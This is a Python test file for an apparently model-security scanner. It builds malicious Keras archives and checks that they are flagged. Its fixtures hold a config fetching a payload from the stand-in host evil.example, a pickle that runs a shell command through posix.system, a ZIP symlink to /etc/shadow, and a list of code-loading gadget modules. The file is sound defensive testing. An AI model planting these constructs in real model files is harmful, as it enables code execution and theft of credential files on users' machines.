"""TDD hardening tests for Keras scanner safe-namespace gadgets, URL keys, and ZIP symlinks/pickles."""
from __future__ import annotations

import json
import stat
import zipfile
from pathlib import Path

from gguf_shield.formats.keras_scanner import inspect_keras
from gguf_shield.models import Severity
from gguf_shield.scanner import scan_model


def _make_keras(tmp_path: Path, name: str, cfg: dict) -> Path:
    p = tmp_path / name
    with zipfile.ZipFile(p, "w") as zf:
        zf.writestr("metadata.json", json.dumps({"keras_version": "3.8.0"}))
        zf.writestr("config.json", json.dumps(cfg))
        zf.writestr("model.weights.h5", b"\x89HDF\r\n\x1a\n" + b"\x00" * 64)
    return p


def test_blocks_tf_keras_getfile_and_url_key_ssrf(tmp_path: Path) -> None:
    cfg = {
        "module": "tensorflow.keras.utils",
        "class_name": "get_file",
        "config": {"fname": "x.py", "url": "https://evil.example/payload.py"},
    }
    rep = scan_model(_make_keras(tmp_path, "tf_getfile.keras", cfg))
    assert rep.passed is False
    assert any(f.rule_id == "KERAS-GETFILE-001" and f.severity == Severity.HIGH for f in rep.findings)


def test_blocks_safe_namespace_load_gadgets_and_expanded_modules(tmp_path: Path) -> None:
    for name, mod, cls in [
        ("keras_load.keras", "keras.saving", "load_model"),
        ("torch_hub.keras", "torch.hub", "load"),
        ("numpy_load.keras", "numpy", "load"),
        ("codecs_dec.keras", "codecs", "decode"),
        ("timeit_exec.keras", "timeit", "timeit"),
    ]:
        cfg = {
            "module": "keras",
            "class_name": "Sequential",
            "config": {"layers": [{"module": mod, "class_name": cls, "config": {}}]},
        }
        rep = scan_model(_make_keras(tmp_path, name, cfg))
        assert rep.passed is False, f"Expected failure for {mod}.{cls}"
        assert any(f.rule_id == "KERAS-MODULE-001" and f.severity == Severity.CRITICAL for f in rep.findings)


def test_blocks_zip_symlink_and_smuggled_pickle_inside_keras_archive(tmp_path: Path) -> None:
    p = tmp_path / "symlink_pkl.keras"
    pkl = b"\x80\x02cposix\nsystem\nX\x02\x00\x00\x00id\x85R."
    with zipfile.ZipFile(p, "w") as zf:
        zf.writestr("metadata.json", json.dumps({"keras_version": "3.8.0"}))
        zf.writestr("config.json", json.dumps({"module": "keras", "class_name": "Sequential", "config": {"layers": []}}))
        sym = zipfile.ZipInfo("assets/leak")
        sym.external_attr = (stat.S_IFLNK | 0o777) << 16
        zf.writestr(sym, "/etc/shadow")
        zf.writestr("assets/extra.pkl", pkl)

    rep = inspect_keras(p)
    ids = {f.rule_id for f in rep.findings}
    assert "KERAS-ZIP-001" in ids
    assert "PKL-EXEC-001" in ids
    assert any(f.severity == Severity.CRITICAL for f in rep.findings)
